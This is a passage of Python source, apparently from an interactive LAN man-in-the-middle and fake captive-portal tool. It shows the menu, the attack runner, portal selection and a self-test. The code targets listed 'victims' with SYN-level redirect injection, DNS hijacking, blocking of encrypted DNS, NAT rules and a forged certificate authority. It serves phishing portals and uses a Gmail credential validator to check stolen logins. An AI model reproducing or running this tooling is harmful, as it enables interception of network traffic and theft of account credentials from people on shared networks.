        print(f"  {C.B}{C.RED}INSTANT REDIRECT ENGINE:{C.R}")
        cfg.syn_inject = confirm(
            "  Inject SYN→302 at wire level (INSTANT redirect)?",
            default=True)
        cfg.race_upstream_dns = confirm(
            "  Race upstream DNS + TTL=1s?", default=True)
        if cfg.race_upstream_dns:
            cfg.dns_ttl = 1
        print()
        print(f"  {C.B}{C.GRN}CAPTIVE POPUP:{C.R}")
        dns_ip = ask("  DNS answer IP (gateway/self)",
                     default=cfg.dns_answer_ip) or cfg.dns_answer_ip
        cfg.dns_answer_ip = dns_ip if dns_ip in ("gateway", "self") else "gateway"
        print(f"    {C.D}→ {cfg.dns_answer_ip}  "
              f"(gateway is required for OS captive popup){C.R}")
        portal_meta = PORTALS.get(cfg.portal_key, {})
        if portal_meta.get("validate_google"):
            cfg.validate_google = confirm(
                "  Enable Gmail credential validator?", default=True)
        section_end()

        print()
        print(f"  {C.B}Attack plan:{C.R}")
        print(f"    · Portal       : {PORTALS[cfg.portal_key]['name']}")
        print(f"    · Profile      : {cfg.profile}")
        print(f"    · Victims      : {len(victims)}")
        print(f"    · HTTP/HTTPS   : {cfg.http_port} / {cfg.https_port}")
        print(f"    · SYN-302      : {'YES' if cfg.syn_inject else 'no'}")
        print(f"    · DNS TTL      : {cfg.dns_ttl}s → {cfg.dns_answer_ip}")
        print(f"    · DoT/DoH block: {'YES' if cfg.block_dot else 'no'}")
        if PORTALS.get(cfg.portal_key, {}).get("validate_google"):
            print(f"    · Gmail validator: "
                  f"{'YES' if cfg.validate_google else 'no'}")
        print()

        if not confirm("Execute?", default=False):
            log("Cancelled.", "info")
            time.sleep(0.6)
            return

        try:
            cfg.save(CONFIG_PATH)
        except Exception:
            pass

        portal = None
        hijacker = None
        sink = None
        try:
            self.session = Session(Path(cfg.session_dir), cfg.max_sessions_kept)
            self.ca = CertAuthority(Path(cfg.cert_dir))

            # ─── FIX: pre-gen critical SNI hosts BEFORE portal start ───
            log("Pre-generating certs for OS probe hostnames...", "info")
            self.ca.pregen_critical_sync()
            log("Critical certs ready.", "ok")

            if PORTALS.get(cfg.portal_key, {}).get("validate_google") and cfg.validate_google:
                self.session.gmail_validator = GmailValidator(
                    timeout=cfg.validate_timeout, workers=4)

            if cfg.sink_other_tcp:
                sink = TCPSink(cfg.sink_port)
                sink.start()
                cfg.sink_port = sink.port
                self.sink = sink

            if confirm("Install iptables NAT rules?", default=True):
                log("Installing smart NAT rules...", "info")
                self.tuner.install_nat(cfg)

            log("Starting portal...", "info")
            portal = PortalServer(cfg, self.session, self.ca)
            portal.gmail_validator = self.session.gmail_validator
            portal.start()
            log(f"HTTP:  http://{cfg.my_ip}:{cfg.http_port}/", "ok")
            log(f"HTTPS: https://{cfg.my_ip}:{cfg.https_port}/", "ok")
            print()

            hijacker = Hijacker(cfg, self.session, victims, cfg.gateway_ip)
            hijacker.ca = self.ca
            hijacker.run()
        finally:
            if portal:
                try: portal.stop()
                except Exception: pass
            if sink:
                try: sink.stop()
                except Exception: pass
                self.sink = None
            try: self.tuner.remove_all()
            except Exception: pass

        if self.session:
            summary = self.session.export()
            summary["portal"] = PORTALS[cfg.portal_key]["name"]
        if portal: portal.print_summary()
        if sink:
            print(f"\n  {C.B}Sink hits (non-{cfg.http_port}/{cfg.https_port} TCP):"
                  f"{C.R} {sink.hits:,}")
        if self.session:
            log(f"Session saved to {self.session.dir}", "ok")
        input(f"\n  {C.YEL}ENTER to return...{C.R}")

    def run_portal_only(self) -> None:
        self._refresh_interface_facts(force=True)
        cfg = self.cfg

        banner()
        section("PORTAL SERVER ONLY")
        section_end()
        key = select_portal()
        if not key: return
        cfg.portal_key = key

        cfg.http_port = int(ask("HTTP port", default=str(cfg.http_port)) or cfg.http_port)
        cfg.https_port = int(ask("HTTPS port", default=str(cfg.https_port)) or cfg.https_port)

        portal = None
        try:
            self.session = Session(Path(cfg.session_dir), cfg.max_sessions_kept)
            self.ca = CertAuthority(Path(cfg.cert_dir))
            log("Pre-generating critical probe certs...", "info")
            self.ca.pregen_critical_sync()
            if PORTALS.get(cfg.portal_key, {}).get("validate_google"):
                self.session.gmail_validator = GmailValidator(
                    timeout=cfg.validate_timeout, workers=4)
            banner()
            portal = PortalServer(cfg, self.session, self.ca)
            portal.gmail_validator = self.session.gmail_validator
            portal.start()
            log(f"HTTP:  http://{cfg.my_ip}:{cfg.http_port}/", "ok")
            log(f"HTTPS: https://{cfg.my_ip}:{cfg.https_port}/", "ok")
            print(f"  {C.D}Press Ctrl+C once to stop.{C.R}\n")
            try:
                while True: time.sleep(1)
            except KeyboardInterrupt: pass
        finally:
            if portal:
                try: portal.stop()
                except Exception: pass

        if self.session: self.session.export()
        if portal: portal.print_summary()
        if self.session:
            log(f"Session saved to {self.session.dir}", "ok")
        input(f"  {C.YEL}ENTER to return...{C.R}")

    def run_selftest(self) -> None:
        """
        Start the portal and probe every captive-detection endpoint
        from localhost, verifying the OS contract. Prints a report.
        """
        self._refresh_interface_facts(force=True)
        cfg = self.cfg
        banner()
        section("CAPTIVE PORTAL SELF-TEST")
        print(f"  {C.D}Verifying every OS probe returns a captive trigger.{C.R}")
        section_end()

        self.session = Session(Path(cfg.session_dir), cfg.max_sessions_kept)
        self.ca = CertAuthority(Path(cfg.cert_dir))
        self.ca.pregen_critical_sync()
        portal = PortalServer(cfg, self.session, self.ca)
        # use a random free port for the test to not conflict
        test_port = pick_free_port()
        cfg.http_port = test_port
        cfg.bind_standard_ports = False
        portal.start()
        time.sleep(0.5)

        base = f"http://127.0.0.1:{test_port}"
        checks = [
            # (path, expected_status, expected-body-check, description)
            ("/generate_204", {204, 302}, None,
             "Android: 204→online; anything else→popup"),
            ("/hotspot-detect.html", {200},
             lambda b: b"Success" not in b,
             "iOS/macOS: needs NOT 'Success' body to popup"),
            ("/library/test/success.html", {200},
             lambda b: b"Success" not in b,
             "iOS legacy path — same rule"),
            ("/ncsi.txt", {200},
             lambda b: b.strip() != b"Microsoft NCSI",
             "Windows NCSI: needs NOT 'Microsoft NCSI' to popup"),
            ("/connecttest.txt", {200},
             lambda b: b.strip() != b"Microsoft Connect Test",
             "Windows ConnectTest: needs NOT exact string to popup"),
            ("/success.txt", {200},
             lambda b: b.strip() != b"success",
             "Firefox: needs NOT 'success' to popup"),
        ]
        ctx = ssl._create_unverified_context()
        all_ok = True
        for path, expected_statuses, body_check, desc in checks:
            try:
                req = urllib.request.Request(base + path, method="GET")
                try:
                    resp = urllib.request.urlopen(req, timeout=3, context=ctx)
                    status = resp.status
                    body = resp.read(4096)
                except urllib.error.HTTPError as e:
                    status = e.code
                    body = e.read(4096)
                ok = status in expected_statuses
                if ok and body_check:
                    ok = body_check(body)
                mark = f"{C.GRN}✔ PASS{C.R}" if ok else f"{C.RED}✘ FAIL{C.R}"
                if not ok:
                    all_ok = False
                print(f"    {mark}  {path:<28} "
                      f"status={status}  {C.D}{desc}{C.R}")
            except Exception as e:
                all_ok = False
                print(f"    {C.RED}✘ ERROR{C.R} {path:<28} {e}")

        print()
        # Server header check
        try:
            req = urllib.request.Request(base + "/generate_204", method="GET")
            try:
                resp = urllib.request.urlopen(req, timeout=3)
                headers = dict(resp.headers)
            except urllib.error.HTTPError as e:
                headers = dict(e.headers)
            if "Server" in headers:
                all_ok = False
                print(f"    {C.RED}✘ FAIL{C.R}  Server header present: "
                      f"{headers['Server']}")
            else:
                print(f"    {C.GRN}✔ PASS{C.R}  Server header stripped "
                      f"(required for Win11 NCSI)")
        except Exception as e:
            print(f"    {C.YEL}? SKIP{C.R}  Header check failed: {e}")

        portal.stop()
        self.session.close()
        section_end()
        if all_ok:
            print(f"  {C.GRN}{C.B}ALL CHECKS PASSED — captive popup should work.{C.R}")
        else:
            print(f"  {C.RED}{C.B}Some checks FAILED — captive popup may not fire.{C.R}")
        input(f"\n  {C.YEL}ENTER to return...{C.R}")

# ═════════════════════════════════════════════════════════════════════
# UI
# ═════════════════════════════════════════════════════════════════════

def select_portal() -> Optional[str]:
    print()
    print(f"  {C.B}{C.WHT}SELECT PORTAL DESIGN{C.R}\n")
    for k, p in PORTALS.items():
        tag = ""
        if p.get("validate_google"):
            tag = f" {C.GRN}[validator]{C.R}"
        print(f"    {C.B}[{k:>2}]{C.R}  {p['icon']:<4} "
              f"{C.B}{p['name']:<22}{C.R} "
              f"{C.D}{p['desc']}{C.R}{tag}")
    print(f"    {C.B}[ 0]{C.R}  Back\n")
    ch = ask("Choice", default="")
    return ch if ch in PORTALS else None


def draw_main_menu(app: App) -> str:
    app._refresh_interface_facts()
    cfg = app.cfg

    banner()
    print(f"  {C.B}Interface :{C.R} {C.CYN}{cfg.iface}{C.R}"
          f"{' (wireless)' if is_wireless(cfg.iface) else ''}")
    print(f"  {C.B}Your IP   :{C.R} {C.CYN}{cfg.my_ip}{C.R}")
    if cfg.subnet:
        print(f"  {C.B}Subnet    :{C.R} {C.CYN}{cfg.subnet}{C.R}")
    ipf = "ON" if SystemTuner.forwarding_enabled() else "OFF"
    ipf_c = C.GRN if ipf == "ON" else C.RED
    print(f"  {C.B}IP forward:{C.R} {ipf_c}{ipf}{C.R}")
    print(f"  {C.B}Firewall  :{C.R} {app.tuner.detect_backend()}")
    print()
    print(f"""{C.B}{C.YEL}  ┌── MAIN MENU ─────────────────────────────────────────────┐{C.R}
  {C.B}[1]{C.R}  {C.RED}Full-LAN MITM{C.R}                {C.D}instant redirect engine
  {C.B}[2]{C.R}  {C.MAG}Portal server only{C.R}          {C.D}just run Flask
  {C.B}[3]{C.R}  {C.GRN}Captive portal self-test{C.R}      {C.D}verify probe contract
  {C.B}[4]{C.R}  Enable IP forwarding
  {C.B}[5]{C.R}  Regenerate CA
  {C.B}[6]{C.R}  Change interface
  {C.B}[0]{C.R}  Exit
{C.B}{C.YEL}  └──────────────────────────────────────────────────────────┘{C.R}
""")
    return ask("Select", default="") or ""


def change_interface(app: App) -> None:
    names = iface_list_names()
    print()
    for i, itf in enumerate(names):
        wl = " (wireless)" if is_wireless(itf) else ""
        print(f"    {C.B}[{i}]{C.R} {itf}{wl}  {C.D}{get_iface_ip(itf)}{C.R}")
    pick = ask("Choose", default="")
    if pick and pick.isdigit() and 0 <= int(pick) < len(names):
        app.cfg.iface = names[int(pick)]
        log(f"Interface → {app.cfg.iface}", "ok")
        time.sleep(0.4)


def main() -> None:
    if os.name != "nt":
        try:
            if os.geteuid() != 0:
                print(f"{C.YEL}⚠ Not running as root — some features will fail.{C.R}")
                print(f"{C.D}  Try: sudo python {sys.argv[0]}{C.R}\n")
                time.sleep(1.5)
        except AttributeError:
            pass

    app = App()

    try:
        loaded = Config.load(CONFIG_PATH)
        if loaded:
            if loaded.iface and loaded.iface in iface_list_names():
                app.cfg = loaded
    except Exception:
        pass

    if threading.current_thread() is threading.main_thread():
        def _sigint(_sig, _frm):
            print(f"\n{C.YEL}Stopping...{C.R}")
            app._cleanup()
            sys.exit(0)
        try:
            signal.signal(signal.SIGINT, _sigint)
        except Exception:
            pass

        def _term(_sig, _frm):
            app._cleanup()
            sys.exit(0)
        try:
            signal.signal(signal.SIGTERM, _term)
        except Exception:
            pass

    def _regen_ca():
        try:
            for f in (Path(app.cfg.cert_dir) / "ca.crt",
                      Path(app.cfg.cert_dir) / "ca.key"):
                if f.exists():
                    f.unlink()
            app.ca = CertAuthority(Path(app.cfg.cert_dir))
            log("CA regenerated.", "ok")
        except Exception as e:
            log(f"CA regen failed: {e}", "error")
        time.sleep(0.6)

    def _enable_fwd():
        app.tuner.enable_forwarding()
        log("IP forwarding enabled.", "ok")
        time.sleep(0.6)

    actions: dict[str, Callable[[], None]] = {
        "1": app.run_full_lan,
        "2": app.run_portal_only,
        "3": app.run_selftest,
        "4": _enable_fwd,
        "5": _regen_ca,
        "6": lambda: change_interface(app),
    }

    try:
        while True:
            ch = draw_main_menu(app)
            if ch in ("0", ""):
                print(f"\n  {C.CYN}Stay safe. 👋{C.R}\n")
                return
            fn = actions.get(ch)
            if fn: fn()
    finally:
        app._cleanup()


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{C.YEL}Interrupted.{C.R}")
